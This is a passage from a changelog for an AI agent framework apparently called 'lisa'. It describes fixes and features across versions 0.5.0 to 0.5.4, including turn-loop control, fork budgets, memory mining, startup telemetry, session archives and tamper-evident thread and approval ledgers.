  target mode's scoped capability ceiling, so the active mode's scoped
  ``max_capability_calls`` changes with the handoff instead of
  constraining downstream modes with the entry mode's cap (a ``thinker``
  cap no longer consumes the ``coding_design`` cap after a successful
  handoff). Session-level limits remain the outer whole-turn envelope.
- A productive action mode with a verified write receipt is exempt from
  the same-stage no-transition cap and remains bounded by the
  whole-turn call/token/wall budgets; read-only and pre-write loops
  remain subject to the cap.
- The sandbox runner reaches tools dispatched by the model: the
  ``_to_tool_context`` copy dropped ``sandbox_runner``, so a contained
  tool failed closed with "no sandbox implementation is active" only
  when the model itself dispatched it (the 2026-11-15 turn-1313
  incident). Tests:
  ``kernel/tests/test_turn_runner_tool_dispatch.py``.
- ``lisa-e2e`` resolves the packs venv interpreter per-platform
  (``bin/python`` when present, else ``Scripts\python.exe``), so Windows
  e2e runs no longer fail at venv setup, and the powershell pack is
  registered in ``e2etest/packs.yml`` for its Windows sandbox scenario.

- A parent turn whose fork fan-out returned mixed results surfaces a
  per-child outcome digest instead of the canned "Fork child turns failed
  … Their results are unverified." line. The loop still breaks on a
  non-ok child (terminal dispatch failure), but the digest renders every
  child's status, its verified write receipts as a "verify and continue"
  resume hint, the cause, and its partial output — so a partially
  successful fan-out (the 2026-11-13 turn 1258 incident: 3/5 children
  succeeded, one of them with write receipts in an owned worktree) can
  be resumed instead of being mislabeled as total failure. Tests:
  ``kernel/tests/test_turn_runner.py``.
- ``classify_child_turn`` no longer accepts a reasoning-only completion
  as a completed sub-turn. A child that consumed its completion budget
  on reasoning (``content_source="reasoning_tail"``, the labeled
  thinking-tail quote) is ``interrupted`` with a re-dispatch hint; its
  tail quote still rides ``output_text`` for the parent's digest. A
  verified write receipt beats the gate — a child that landed its write
  but never surfaced an answer is still ``complete``. Previously the
  >150-char caveat counted toward dense-content acceptance and two
  thinking-overflow fork children reported ``ok`` (turn 1258). Tests:
  ``kernel/tests/test_child_turn_approval.py``,
  ``kernel/tests/test_turn_runner.py``.
- Fork child budgets can no longer be starved below one honest attempt's
  envelope by a large fan-out. ``_fork_child_budget`` raises a divided
  share that falls below the new ``fork_child_min_tool_calls`` (75) /
  ``fork_child_min_total_tokens`` (300K) kernel floors; unlimited (0)
  parent fields stay unlimited. The 150/5 = 30-call share of a 5-way
  fan-out terminated a test-slice worker with "turn budget exhausted"
  after 31 read calls (turn 1258). Tests:
  ``kernel/tests/test_turn_runner_transitions.py``.

- Structured-output operations recover truncated model payloads before
  validation: ``parse_structured_payload`` runs one normalization pass —
  ``salvage_truncated_envelope`` (rebuild a closed JSON envelope from a
  token-truncated one, element-wise over a masked copy that keeps every
  complete object) then ``unwrap_nested_envelope`` — so the distiller's
  ``{"facts": [...]}`` shape survives a mid-array token cutoff instead of
  crash-looping ``synthesize_and_store_learning`` (34 failures Nov 8-11).
  Recovered payloads still have to satisfy the operation's schema, and
  string-only or never-opened payloads pass through unchanged. Tests:

  ``kernel/tests/test_operations_structured_output.py``.

- History anchors are served only when the kernel issued them: the
  live-message half of the issuance check now parses the candidate as a
  whole-message stub (via ``kernel.history.stub_anchor``) instead of
  substring-matching the stub prose, so a stub quoted inside another
  tool's output no longer authorizes running the owning pack's
  ``resolve_history_anchor`` with anchor-derived parameters. The fold
  paths release folded bytes through the new
  ``LiveArrayEstimator.release`` instead of writing the estimator's
  private fields. Tests: ``kernel/tests/test_history_anchor_issuance.py``.

- packstest no longer evicts unrelated ``lisa_packs`` modules when it makes
  a pack checkout importable. It now drops only the ``lisa_packs.<slug>``
  modules the checkout itself provides that resolved elsewhere, and it puts
  the checkout's namespace portion first. Previously, loading a second
  checkout evicted the whole namespace, so later tests patched fresh module
  objects while calling the old functions, which failed depending on test
  order. Tests: ``packstest/tests/test_self.py``.
- MCP server ERROR+ evidence no longer forks a per-server ledger:
  ``configure_logging``'s default composed ``errors.jsonl`` as a sibling
  of every rotating log, so servers logging under the canonical
  ``<data_dir>/logs/mcp/`` subtree each wrote an orphan ledger the
  forensics reader never reads (2026-11-11 split-brain diagnosis — an
  active ``logs/errors.jsonl`` beside empty ``logs/mcp/errors.jsonl``).
  Canonical-layout logs now route to the host ledger
  ``<data_dir>/logs/errors.jsonl``; explicit ``errors_path`` callers and
  non-canonical layouts keep their existing destinations. Tests:
  ``sdk/tests/test_errors_ledger.py``.
- Model discovery now uses the limits and capabilities providers publish:
  - **Output ceilings:** Anthropic ``max_tokens``, Google
    ``outputTokenLimit`` and OpenRouter
    ``top_provider.max_completion_tokens`` become the manifest's
    ``max_completion_tokens``. Values the loader would reject (below 1024
    or above ``context_window``) are omitted.
  - **Anthropic:** ``max_input_tokens`` sets ``context_window``;
    ``capabilities`` sets vision, structured output and reasoning;
    ``line`` sets the tier; ``lifecycle: retired`` models are dropped.
    ``thinking_model`` follows ``capabilities.thinking.types.enabled``,
    because the gateway sends manual thinking.
  - **Google:** the ``thinking`` flag sets ``thinking_model``.
  - **Precedence:** ``known_models.yaml`` no longer overrides a field the
    provider published for that model; it only fills gaps.
- The Anthropic gateway sent ``budget_tokens == max_tokens``, which the
  Messages API rejects. It now reserves a quarter of ``max_tokens`` for the
  reply, and omits ``thinking`` when the budget would fall below 1024.
  Tests: ``runtime/src/runtime/model_discovery/tests/test_discovery_metadata.py``,
  ``sdk/tests/test_anthropic_gateway.py``.

## [0.5.4] - 2026-11-11

### Added

- Boot variant for the startup benchmark harness: an optional ``--boot``
  probe runs the full ``build_runtime`` composition in a fresh interpreter
  against a seeded minimal ``models.yaml`` stub manifest (deterministic,
  no provider endpoint; in-process MCP keeps it subprocess-free), then
  times ``HostRuntime.aclose()``. The report gains a teardown column,
  publishing the teardown half of the spec's lifecycle gate.
- Monotonic boot-stage instrumentation (Slice C of `docs/SPEC/PROMPT_STARTUP.md`,
  framework half): every `build_runtime` boot emits structured JSON lines on the
  `lisa.startup` logger — begin/end/error with monotonic durations for runtime
  construction, state-snapshot load, framework discovery, `setup_framework`,
  runtime configuration and MCP config compilation; a `boot_complete` boundary
  marker with seconds-since-boot; pool-readiness timing in `ensure_pool_ready`;
  a first-provider `model_submission_ready` marker at the host gateway seam;
  and a shared-session warm inventory (server commands and counts only). A
  per-process boot invocation id ties the lines together, and
  `warn_if_repeat_setup` warns on the second `setup_framework` invocation in a
  process — the trace-side evidence for the spec's apparent-repeated-bootstrap
  investigation (cProfile call counts include coroutine resumes and do not
  prove two runtime constructions). No prompt text, credentials, environment
  values or private content appears in any payload. Tests:
  `runtime/tests/test_startup_telemetry.py`,
  `kernel/tests/test_shared_stdio_inventory.py`.
- In-process catalog/content sources for the kernel's synchronous adapters
  (Slice B of `docs/SPEC/PROMPT_STARTUP.md`): the host now injects
  `DirectCatalogSource` / `DirectContentSource` (which call the same
  `sdk.content` builders the `lisa-catalog` / `lisa-content` MCP servers
  wrap) behind the new kernel contracts `CatalogSource` / `ContentSource`
  whenever the existing in-process MCP selection is active — eliminating
  the two stdio subprocess spawns from the prompt-ready path without
  importing sdk/mcp_server/runtime into the kernel. Source configuration is
  resolved once into a frozen `CatalogSourceConfig` mirroring the stdio
  env payload for byte-identical inputs; no `os.environ` mutation on the
  in-process path; a source failure raises rather than silently falling
  back to a subprocess; the shared SDK catalog cache invalidation stays
  explicit; and `lisa-catalog` remains warm/published through the MCP
  pool's in-process transport because its tools stay model-facing. Parity
  fixtures drive the same corpus through both transports (competing
  providers, overlays, ambient MCP tools, Unicode/spaced paths, traversal
  attempts, missing content, two-config isolation). Tests:
  `sdk/tests/test_catalog_sources.py`,
  `kernel/tests/test_catalog_source_adapters.py`; stdio ↔ direct parity:
  `mcp_server/tests/test_catalog_parity.py`.
- Framework-build session leases and a content-refresh boundary (Slice A of
  `docs/SPEC/PROMPT_STARTUP.md`): `setup_framework` acquires an epoch lease
  from the shared catalog/content stdio host before constructing its
  adapters, invalidates the previous build's server-side content cache and
  the kernel's workflow-catalog snapshot while the previous sessions can
  still serve the invalidation, then releases the previous lease — so a
  rebuilt framework gets fresh subprocesses with clean caches (edits to
  authored content are visible after a rebuild) and servers from a
  still-open runtime are never stopped underneath it. Releasing a lease
  stops exactly its own build's sessions; `RuntimeResources.aclose()`
  releases the runtime's lease on both the sync and deferred teardown
  paths, and a build that fails partway through releases its own. Using a
  session handle after its lease was released raises instead of silently
  spawning a replacement.
- Controlled startup benchmark harness (Slice E framework half of
  ``docs/SPEC/PROMPT_STARTUP.md``): ``runtime.startup_benchmark`` plus
  ``scripts/startup_benchmark.py`` run fresh-process probes under identical
  interpreter conditions, report first-run (cold) effects separately from
  steady-state (warm) samples, aggregate p50/p95/min/max wall times, and
  capture the Slice C ``lisa.startup`` telemetry — stage durations (summed
  per stage), distinct ``setup_framework`` invocation counts from begin
  events (the dedup-investigation evidence; cProfile call counts include
  coroutine resumes and do not), ``repeat_setup_detected`` flags, and
  shared-session inventory counts. Child probes report resolved module
  paths, and each report row carries the deepest common module root so a
  checkout report states which package tree served the samples. A failed
  probe records a failed sample instead of destroying the sweep. Tests:
  ``runtime/tests/test_startup_benchmark.py``.
- Session-source archive + `/session` command: every boot now writes its
  resolved session source (``from:``/``body:`` directives already expanded)
  to ``<data_dir>/state/sessions/<plan-digest>.md`` with a ``.meta.json``
  sidecar recording the source URI. A turn continuation stamps the compiled
  plan digest, the resume guard fails closed across a session-file edit
  ("Continuation belongs to a different turn identity or session plan"), and
  before the archive that failure had no lever: the saved digest named bytes
  that no longer existed anywhere. Restoring the archived bytes restores the
  digest (the plan is content-addressed, URI-scoped: the digest payload
  includes ``source_uri``, so the restore replays at the recorded path and
  verifies against the archived digest, snapshotting the replaced file as
  ``.bak``). ``/session`` reports whether the latest paused turn is
  resumable, lists the archive, and performs the verified restore; the boot
  hook is idempotent, skips injected plans, and degrades to a log line on
  failure. Tests: ``runtime/tests/test_session_archive.py``,
  ``runtime/tests/test_session_command.py``,
  ``runtime/tests/test_session_archive_boot.py``.

### Fixed

- Nested duplicate ``lisa.startup`` telemetry spans removed: both
  ``runtime.bootstrap`` and ``runtime.mcp_pool`` wrapped
  ``discover_framework`` and ``setup_framework`` in same-named ``stage()``
  contexts, so one real invocation emitted two begin/end pairs and Slice
  E's summed ``stage_durations`` overstated ``setup_framework`` ~2x
  (~2.59 s reported vs ~1.30 s real in the dedup-investigation boot).
  ``mcp_pool`` is now the single owner of both stages; the stage-sequence
  test fakes mirror that self-instrumentation so a reintroduced outer
  wrapper fails the test. Tests: ``runtime/tests/test_startup_telemetry.py``.

- ``--no-thread`` runs crashed the moment a tool result needed durable
  projection: ``project_thread_messages`` raised "Tool-result projection
  requires a thread storage path" (PROMPT_STARTUP Slice D). ``HostPaths``
  now derives an ``ephemeral_results_path`` under the rm-safe cache tree
  when ``no_thread`` is set, and projection, replay projection, spill
  hooks, and model-request recording fall back to it — same ``r<sha256>``
  result-object contract, dereferenceable for the session, zero thread
  artifacts created. Continuations still require the durable thread store.
  ``persist_request`` now takes the fallback path as its second parameter
  (before ``request``) so the turn-loop's two-path
  ``functools.partial`` binds correctly — the snapshot was landing in the
  path slot and every recorded turn failed with "got multiple values for
  argument 'thread_path'". Tests:
  ``runtime/tests/test_no_thread_projection.py``.

- Resuming a turn paused under an operator `[task_goal: diagnostic]`
  declaration failed the continuation identity guard ("Continuation
  belongs to a different turn identity or session plan") on every resume
  path: the declaration was consumed and stripped at the original turn's
  start, so the resumed query carried no marker and the rebuilt hooks kept
  the `implementation` default while `TurnIdentity.same_turn` compares the
  goal. The resume paths now thread the saved continuation's `task_goal`
  (and, for the pause-phrase path, its `task_id`) through to the rebuilt
  identity instead of re-deriving it from marker-free text. Same class as
  the 0.5.3 turn_index exclusion; the goal stays decisive for a genuinely
  different task. Tests:
  `runtime/tests/test_core_services.py::test_a_paused_diagnostic_turn_resumes_with_its_declared_task_goal`,
  `kernel/tests/test_turn_continuation.py`.

- The `delegate` and `fork` operations' `timeout_seconds` raised from
  900 to 1800: long-running sub-turns of long-running agents (their own
  budgets and validation intact) were being cut off by a ceiling sized
  for ordinary turns.

### Removed

- The `self_model` operation's dead mode-support check (a `mode_kind` of
  `workflow`, `browser`, or `image` — values `ModeKind` no longer admits) and
  the limitation / known-unknown builders it alone fed, plus the stale
  "browser" mention in the kernel seams docstring. No kernel browser seam
  exists; browser capability is specified as an MCP-backed pack.
- The `self_model` operation's hardcoded `little_lisa` host claim (identity
  entry, `host:little_lisa` source ref, and grounding summary). No host
  identity reaches the operation context, so the identity entry now reports
  only the acting user.

## [0.5.3] - 2026-11-09

### Changed

- The two memory distillers' retry ladders are one shared kernel escalation:
  `kernel.operations.structured_output.run_distillation_ladder` (structured
  output → JSON-only re-ask → validation-feedback re-ask naming the failing
  fields and the per-fact cap → assistant-bootstrap prefill) behind a
  `DistillationLadder` policy object. The operations keep only what differs
  (mining's fail-closed parse vs synthesize's prose-fallback parse and their
  failure labels); the next escalation rung is a one-place change instead of
  two hand-rolled loops drifting apart.

### Fixed

- Every in-place resume of a paused turn failed with "Continuation belongs
  to a different turn identity or session plan" (the 2026-10-22 23:31
  incident, and zero successful cap-pause resumes since the comparison
  landed). `TurnIdentity.same_turn` compared `turn_index`, which is a
  forensic join key reserved at turn start (`runtime.thread.reserved_turn`),
  not turn identity: a resumed turn reserves a fresh index so overlapping
  turns never share a number, so the saved continuation's index never
  matched the live one. The index is excluded from the comparison — like
  the already-excluded `thread_store_slug` — while the fields that say
  *whose* turn it is (owner, conversation, surface, session plan digest,
  task) stay decisive: a continuation saved under a different session plan
  or task is still rejected. The guard's error now names the two digests it
  compared, so a genuine digest mismatch (editing
  `config/session_context.md` between a pause and its resume) is
  self-explanatory instead of opaque. Tests:
  `kernel/tests/test_turn_continuation.py`,
  `runtime/tests/test_core_services.py::test_a_paused_turn_saved_under_another_turn_index_still_resumes`.
- Mining distillation crash-loop (2026-11-08..09 incident: 21 consecutive
  `mine_thread_segment` failures, zero segments ever mined): the mining
  distiller now escalates its token budget 2× on the JSON-only retry and
  raises its module default from 640 to 16384 tokens, mirroring
  `synthesize_and_store_learning`'s documented reasoning-model lesson, and
  the operation's timeout moves from the 60s default to an authored 300s.
  The mining slice no longer stops the pass on the first segment failure:
  each segment gets a bounded attempt budget (2) per pass, after which the
  marker advances past it with a warning so one poisoned segment cannot
  starve every later segment forever. Failed segments are surfaced in the
  slice outcome notes.
- The mining distiller gained a third retry rung —
  `kernel.operations.structured_output.assistant_bootstrap_messages`
  prefills the assistant turn with the schema's opening envelope
  (`{"facts": [`), so a reasoning-first model continues inside the JSON
  object instead of answering the re-ask with analysis prose (the poison
  shape the two-rung ladder reproduced). The bootstrap attempt parses the
  concatenation of prefix and continuation; all three rungs failing still
  raises so the slice's quarantine contract holds.
- Forensic reads merge `errors.jsonl` (ERROR+ evidence) with
  `runtime.jsonl` (WARNING+ diagnostics) instead of reading the runtime log
  only when the errors ledger is empty; duplicate rows are deduplicated and
  a source that cannot be read is named under **missing**. Previously
  warning-level records were invisible whenever the errors ledger held any
  rows, and the bundle reported "runtime log: unavailable" over an existing
  file (the incident's own audit could not see its 19 tool-parameter
  rejections).
- Pre-execution dispatch rejections (invalid parameters, mode allowlist,
  unknown id) publish `tool.telemetry` rows before raising, so a rejected
  dispatch is ledger evidence like any other failure instead of vanishing
  from the decisions ledger — the failure shape that let a turn with 19
  rejected tool calls read as "6 dispatches, 0 failed".
- Slice-owned operations (thread mining) publish dispatch telemetry: the
  runtime stores the subscribed telemetry bus of each hook build on the
  session, and the mining slice stamps it onto its off-turn operation
  context, so background crash-loops are visible in the decisions ledger
  with `turn_index: null` (surfacing under *Unattributed records*).

### Added

- Behavioral signals detect a repeated-failure crash-loop: the same target
  failing 5+ times in the window (including off-turn slice work) is
  surfaced as a pattern instead of counting on a per-turn view that never
  sees it.

### Fixed

- The shared distillation ladder's payload type is now generic
  (`run_distillation_ladder` returns the ladder's schema model, not
  `BaseModel`), so the memory distillers' typed returns type-check without
  casts.

## [0.5.2] - 2026-11-08

### Added

- Relocatable profiles root: `LISA_PROFILES_DIR` moves the profiles root
  (`<profiles-dir>/<name>` layout unchanged), so profiles can live in a
  synced folder while the packs venv stays machine-local. A relocated
  profile shares the base data dir's packs venv. Kernel fail-closed
  hardening: missing lifecycle targets and tool errors under an abort
  `pre_turn_failure_policy` fail the turn instead of proceeding.
- Memory pack evals (`tests/evals/test_pack_validity.py`, `eval` marker) and
  an offline scripted e2e scenario (`tests/e2e/dedup_recall.scenario.yml`,
  registered in `e2etest/packs.yml`) that proves the store-then-recall flow
  end to end with surface-scoped records.

### Changed

- **Memory capture is now a write-time upsert (breaking).** The memory pack's
  `synthesize_and_store_learning` and `mine_thread_segment` operations search
  the scoped store for similar existing records before distilling and persist
  a per-fact create/update/skip decision: updates write a superseding record
  (`supersedes_id`) and retire the scoped active original in one transaction;
  duplicates are skipped. Captures are stored as `memory_kind="semantic"` —
  distilled facts, not raw
  conversation events. This replaces the batch
  consolidate-episodic-pressure pipeline (the removed
  `consolidate_semantic` operation), aligning the write path with the
  extract-then-dedup design current agent-memory systems converge on.
- `context.memory.consolidation` (`MemoryConsolidationTuning`) is removed
  (breaking) and replaced by `context.memory.mining`
  (`MemoryMiningTuning`): `enabled`, `trigger`, `preferred_model_id`,
  `mine_operation`, `max_segments_per_slice`. Thread mining keeps running on
  the slice provider under the new tuning.
- `dispute_memory` performs a real supersession: the correction carries the
  `supersedes_id` column link, inherits the disputed record's kind and scope,
  and the original record is retired so it drops out of the active recall
  pool (still queryable with `status=None` for audit). Previously the
  original stayed active at full salience forever.
- Memory recall uses one shared tokenizer (`sdk.memory.lexical`) across the
  store's recall pools and the pack's evidence ranker, and the operation asks
  the backend for candidate headroom above the final evidence limit so the
  relevance-first re-ranker sees the full pool before truncating.
- The memory-mining slice is fixed for production wiring: the slice-provider
  view now carries the durable data root, active user, and model seams, and
  the mining slice builds a real `OperationExecutionContext` instead of a
  bare params dict. Previously the factory left `memory_data_dir=None` and
  the user slug defaulted, so mining and consolidation silently never ran.
- The `mine.marker` sidecar is positional: a marker id missing from the
  segment index (rebuilt store) re-mines from the start instead of silently
  stopping forever — non-destructive because write-time dedup skips records
  that already exist.

### Fixed

- Thread mining leaves a segment pending after an operation exception or
  memory-write failure, stopping the pass before a later segment can advance
  the marker past it. A partial write is retried using write-time dedup.
- Slice-provider content reads report an uninitialized content registry with
  setup guidance instead of an attribute error.
- Memory capture and mining log malformed dedup-search responses before
  proceeding without candidates.
- A failed supersession transaction rolls back its successor and retirement;
  failed dispute writes report an error status instead of a successful result.
- Supersession rejects a missing target ID that would make the successor
  reference and retire itself.
- Dispute and mining report the retirement performed by each superseding
  write rather than assuming a predecessor was still active. Providers that
  do not report the outcome leave it explicitly unknown.
- File-backed approval and recovery stores fail closed on corruption. An
  unreadable, malformed, or non-object store file, or an invalid record,
  raises `ApprovalStoreCorruptError` or `RecoveryStoreCorruptError` instead of
  loading as empty, so the next mutation can no longer overwrite pending
  approvals or open recovery records.

### Removed

- `MemoryRecallContext` (unused) and the vestigial
  `used_semantic_search` / `auto_deep_used` / `uncertainty_note` /
  `semantic_score` / `recency_score` recall fields; the dead
  `_store_mined_facts` helper; the `deep` recall parameter (the deep-synthesis
  flow it described never existed).

### Migration

- Replace `context.memory.consolidation` with `context.memory.mining` in
  session configuration. Remove calls to `consolidate_semantic` and the
  `deep` recall parameter. See
  [memory mining configuration](docs/SESSION_CONTEXT_AUTHORING_GUIDE.md#contextmemorymining).
- External `memory.add` providers must atomically retire the scoped active
  predecessor when `supersedes_id` is supplied; capture, mining, and dispute
  no longer issue a separate `memory.retire` call. Superseding writes now
  return a JSON metadata line containing `memory_id` and boolean
  `supersession_retired` before the built-in server's existing text receipt.
  External providers should return the same metadata so retirement can be
  confirmed; see [memory architecture](docs/MEMORY_ARCHITECTURE.md#write-time-dedup-create--update--skip).
- `dispute_memory`'s `retired` result can be `null` when the provider does not
  confirm the outcome. Mining's `retired_ids` contains only confirmed
  retirements; `not_retired_by_write_ids` and `retirement_unknown_ids` report
  the other outcomes, and `supersession_outcomes` associates each outcome
  with its predecessor and successor.
- Capture results no longer expose `retired_ids`; inspect the stored
  successors' `supersedes_id` links when the prior IDs are needed.
- A corrupt approval or recovery store file is no longer silently reset.
  Repair or remove the file explicitly when
  `ApprovalStoreCorruptError` or `RecoveryStoreCorruptError` is reported;
  a missing file is still treated as empty.

## [0.5.1] - 2026-11-02

### Added

- Opt-in fail-closed mode preparation with `pre_turn_failure_policy: abort`.
  The default continues to isolate enrichment failures.
- Transactional SDK workspace documents with guarded paths, revision checks,
  private authority records, and bounded binary-artifact fingerprints.
- Producer-bound WorkProduct completion proofs that recheck the committed
  revision and referenced input files before accepting completion.
- `lisa-e2e` runs scripted-model scenarios with zero credentials: a bundled
  offline base-data fixture (minimal `models.yaml` + the `web_search` ambient
  overlay) backs hermetic runs, and CI gains an `e2e-smoke` merge-gate job
  that runs the offline smoke scenario on every PR.
- `lisa-e2e repeat` and per-run token/cost roll-ups aggregated from the
  run's durable `token-usage.jsonl` (model calls, prompt/completion tokens,
  cost, per-model totals), included in the verdict bundle.
- `HostRuntime.session.provider_gateways_override`: the supported seam for
  hosts and harnesses to declare provider gateways directly; e2etest's
  scripted model binds through it instead of monkeypatching the private
  gateway resolver.
- `packstest` content-root resolution for all pack layouts (flat,
  `src/lisa_packs/<slug>`, bundled `src/sdk/packs/<slug>`), read from the
  pack's declared entry point with stale-module eviction between checkouts.

### Changed

- Harness test coverage floors raised (packstest 59→68, e2etest 57→73)
  with new driver, CLI, usage-rollup, locator, and runner tests.
- The pack repos' eval suite now ships a `validate_pack` eval per pack
  (bash, markdown, bwrap, serper, personas, finances), with
  `lisa-harness-packstest` as their dev dependency and installed by the
  packs CI gate.

### Fixed

- Preserve session capability bindings when runtime operations compose tools,
  while retaining prompt-operation tool allowlists.
- Memory learning persistence failures report `status: error` with a
  diagnostic instead of a success envelope carrying a ⛔ message, so
  telemetry, effect receipts, and recovery see the outage.
- Bundled operations and tools author `pack_id` so the catalog owner stays
  the distribution name under site-packages installs; configuration keys
  bind at dispatch instead of silently resolving empty.
- The capability-bindings warning names the catalog capabilities that will
  fail at dispatch when a configured owner is absent from the catalog, and
  compile warns when the operation catalog lists operations of packs the
  session did not activate.
- A declared-but-unclaimed capability's not-registered dispatch error names
  the activation fix (`include/required` or `providers.capabilities`) instead
  of a bare server message.
- `merge_sandbox_floor` warns when a merged floor binds a host path that
  does not exist, with per-path attribution (pack or harness); the coding
  pack creates the worktree parent so its floor bind always has a source.

### Known Issues

- Follow-up from post-commit review: aborting preparation must reject missing
  lifecycle targets. The current dispatcher skips unresolved targets even when
  `pre_turn_failure_policy` is `abort`.
- Follow-up from post-commit review: aborting preparation must propagate
  `ToolResult.error` as a failed prerequisite. The current lifecycle adapter
  stores tool errors as result metadata rather than raising. Add regression
  coverage through the actual dispatcher for both cases and retain default
  enrichment isolation.

## [0.5.0] - 2026-10-31

### Added

- **`next_loop_action`: the while-precondition as one ordered pure function
  (F8).** The turn loop's guard sequence is load-bearing but only
  half-uniform: the while-precondition was an anonymous six-way `and`
  conjunction in the `while` header, and the dispatch-tail decision
  (`_resolve_dispatch_loop_action`) still returned a bool break-flag
  instead of the `LoopControl` union F2 established. `_next_loop_action`
  now owns the precondition — one if-chain returning
  `ContinueIteration`/`StopLoop(reason)`, branch order mirroring the
  original conjunction so the first matching condition is the same one
  that would have short-circuited the `and` chain — and the dispatch-tail
  returns `BreakIteration`/`ContinueIteration` in the union vocabulary.
  The full six-point sequence (precondition, lifecycle break,
  completion-`None` break, empty-completion, repeated-batch,
  dispatch-tail) is documented as one list in `_next_loop_action`'s
  docstring and pinned by `test_loop_control_ordering.py`. The lifecycle
  applicator keeps its bool break-flag deliberately: its `False` means
  "proceed with this iteration", a meaning the union has no variant for
  (`ContinueIteration` means skip the model call — a different action).
  No behavior change: the conjunction maps to the if-chain exactly.

- **One handoff-cap predicate (`handoff_cap_exceeded`).** The
  `max_handoffs_per_turn` rule was implemented three times independently —
  the dispatch-time loop guard (`_track_handoff_and_guard_loops`), the
  while-condition terminal-failure check (`_has_terminal_dispatch_failure`),
  and the lifecycle resolver's priority-2b backstop
  (`_handoff_loop_action`) — all agreeing today, but one site drifting to
  `>=` would desync the dispatch guard from the resolver and change which
  handoff gets blocked. One predicate in
  `kernel.turn_phases._lifecycle.handoff_cap_exceeded` now owns the rule;
  all three sites call it, and the exclusive (`>`) boundary is pinned by
  unit tests plus a source-lock test asserting no independent
  `handoff_count > max_handoffs_per_turn` comparison survives. No behavior
  change: the `>` semantics are preserved exactly.

- **One turn state, passed by reference (`_TurnState` mode surface).** The
  turn loop's 13 mode-scoped values (`mode_id`, `mode_config`, `ctx`,
  `tool_schemas`, `capability_manifest`, `routing_hint`,
  `chain_advance_guidance`, `pending_yield`, `handoff_to`,
  `transitioned_to`, `content`, `pre_handoff_text`, `yielded`) lived as
  loop locals packed into and unpacked out of a per-dispatch
  `_ToolDispatchLoopState` round-trip — an out-parameter disguised as a
  dataclass, with the same fact maintained in three places. They now live
  on `_TurnState` (`kernel.turn_phases._turn_state`), written in place by
  the loop and its interceptors; `_ToolDispatchLoopState` and both
  pack/unpack sites are deleted. Mode identity is unified: the loop-local
  `mode_id` is gone in favor of `state.active_mode_id` (the documented
  single writer, `_apply_mode_routing_context`). The suspension snapshot
  (`capture_state`) excludes the new live-object fields — the
  continuation already carries them in its own fields — and the
  deliberate `pending_yield=None` / `yielded=False` resume reset is
  preserved. No behavior change: data-flow only. Tests:
  `kernel/tests/test_turn_loop_strip_tools_resume.py` (attribute-based
  reads, field-order independence).

- **Loop-control tagged union (`kernel.turn_phases._loop_control`).** "What
  does the loop do next" was five incompatible encodings — a
  `Literal["continue", "break", "dispatch"]` on `_PreparedToolCall`, a bare
  `"break"/"continue"` return from the executor, `"dispatch"/"refuse"/"stop"`
  from the repeated-batch guard, and `"break"/"continue"/""` from the
  empty-completion resolver — so reading the loop meant holding five control
  conventions in working memory, and a new guard author picked one by
  imitation. One frozen-dataclass union (`ContinueIteration`,
  `BreakIteration`, `DispatchToolBatch`, `RefuseToolBatch(refusal)`,
  `StopLoop(reason)`) now covers every in-loop guard; consumers dispatch
  with `isinstance`, so an unhandled variant fails statically instead of
  silently falling through a string comparison. The application-side sibling
  of the lifecycle resolver's `LifecycleAction` union. No behavior change:
  every conversion is a mechanical string-to-variant mapping. Tests:
  `kernel/tests/test_loop_control_ordering.py` (variant set, guard order,
  payload variants).

- **Intra-turn context compaction with cache-aware policy.** The mid-turn
  governor (`kernel.turn_phases._compaction`) bounds the live provider
  message array inside a single turn — the accumulation surface behind the
  2026-10-31 turn-1116 failure (61 dispatches full-text resident, ~144K-token
  average calls, output headroom collapse, truncation-and-hallucination
  spiral). An incremental, over-count-biased live-array estimator anchors on
  the kernel's own per-request token count; crossing
  `intra_turn_soft_trigger_share` (default 0.5) of the model window runs ONE
  batched ref-out epoch per crossing by driving the existing
  `fit_request_context` host-projector path (newest-first near-tail eviction,
  previews + `r<sha256>` refs, projection bookkeeping resynced). Large tool
  results are spilled at delivery (`ToolHooks.persist_tool_result` wired by
  the host to the same thread store the projector uses) before they ever
  enter the cached prefix, so normal operation stays append-only and
  dispatches keep prefix-cache hits; eviction is one-way and recovery is a
  dereference. At `intra_turn_hard_ceiling_share` (default 0.65) large
  dispatches are refused with a model-visible message and the loop is
  pointed at a clean finish at the next dispatch boundary — deliberately not
  dependent on the in-flight loop-control adapter. The first mid-turn
  `finish_reason='length'` trips a one-way output circuit-breaker for the
  rest of the turn. Cache economics constants (`intra_turn_cache_read_share`,
  `intra_turn_cache_write_share`) support bust-cost accounting and logging.
  Off-switch: `INTRA_TURN_COMPACTION_ENABLED=false`.
- **Tests:** `kernel/tests/test_intra_turn_compaction.py`

- **Thread-store hash chain — tamper evidence for the primary record.**
  "Append-only" described the writer, not the files: an operator could edit
  or delete any stored entry and nothing could detect it. Every appended
  entry now carries `prev_entry_sha256` (SHA-256 of the previous stored
  entry's raw line), and each seal's index line records the segment's
  terminal-line hash so the chain continues across seal boundaries. Cost is
  one 64 KiB tail-block read per append (the index serves post-seal links —
  no sealed segment is ever decompressed at append time) plus one SHA-256;
  nothing touches the request path or the prompt. New
  `sdk.thread.verify_chain` / `ThreadStore.verify_chain()` walks the whole
  store on demand: it reports `ok`, the notarizable `head_sha256`,
  chained/pre-chain counts, and every divergence with the first named —
  detecting edits, deletions, and index tampering after the fact. The
  honest threat model is documented: it cannot catch a coherent full-store
  rewrite or tampering of the newest entry (nothing links to it yet —
  periodic external notarization of the head closes that window), and
  pre-chain history is reported as unchained rather than pretended to be
  checked. Surfaces: `/forensics <selection> --verify-chain` and
  `turn_forensics(verify_chain=true)`, each appending a one-line status
  note; the ordinary read carries none. Tests:
  `runtime/tests/test_thread_chain_writes.py`,
  `sdk/tests/test_thread_chain_verify.py`,
  `sdk/tests/test_forensics_chain_note.py`.

- **Append-only approval decision ledger — "who authorized what, when."**
  The approval *outcome* was already durable (`approvals.json` holds each
  request's latest state), but the authorizing decisions themselves were
  state-overwrites: a denied-then-expired request left no ordered record of
  who decided what. `FileApprovalService` now appends one row per state
  transition (requested / approved / denied / consumed / expired) to
  `logs/approvals.jsonl` — sealed-never-deleted, sidecar-locked, stamped
  with `sequence`/`ledger_instance` for loss detection — inside the same
  critical section that commits the working store (the working store
  remains authoritative; a ledger append failure warns and never blocks).
  Rows carry the join keys (`turn_index` at request time — `null` for
  off-turn, never `0` — plus `user_slug`/`thread_store_slug`) and the
  decision's provenance: `decision_by` names the operator,
  `decision_source` distinguishes `"operator"` from `"policy"` so a policy
  auto-allow is never misattributed, and deny reasons ride the row.
  `ApprovalInvocation` gained the stamp fields (excluded from
  `action_digest` — turn position is evidence, not action identity, so
  pending-request dedup still works), and `/forensics` +
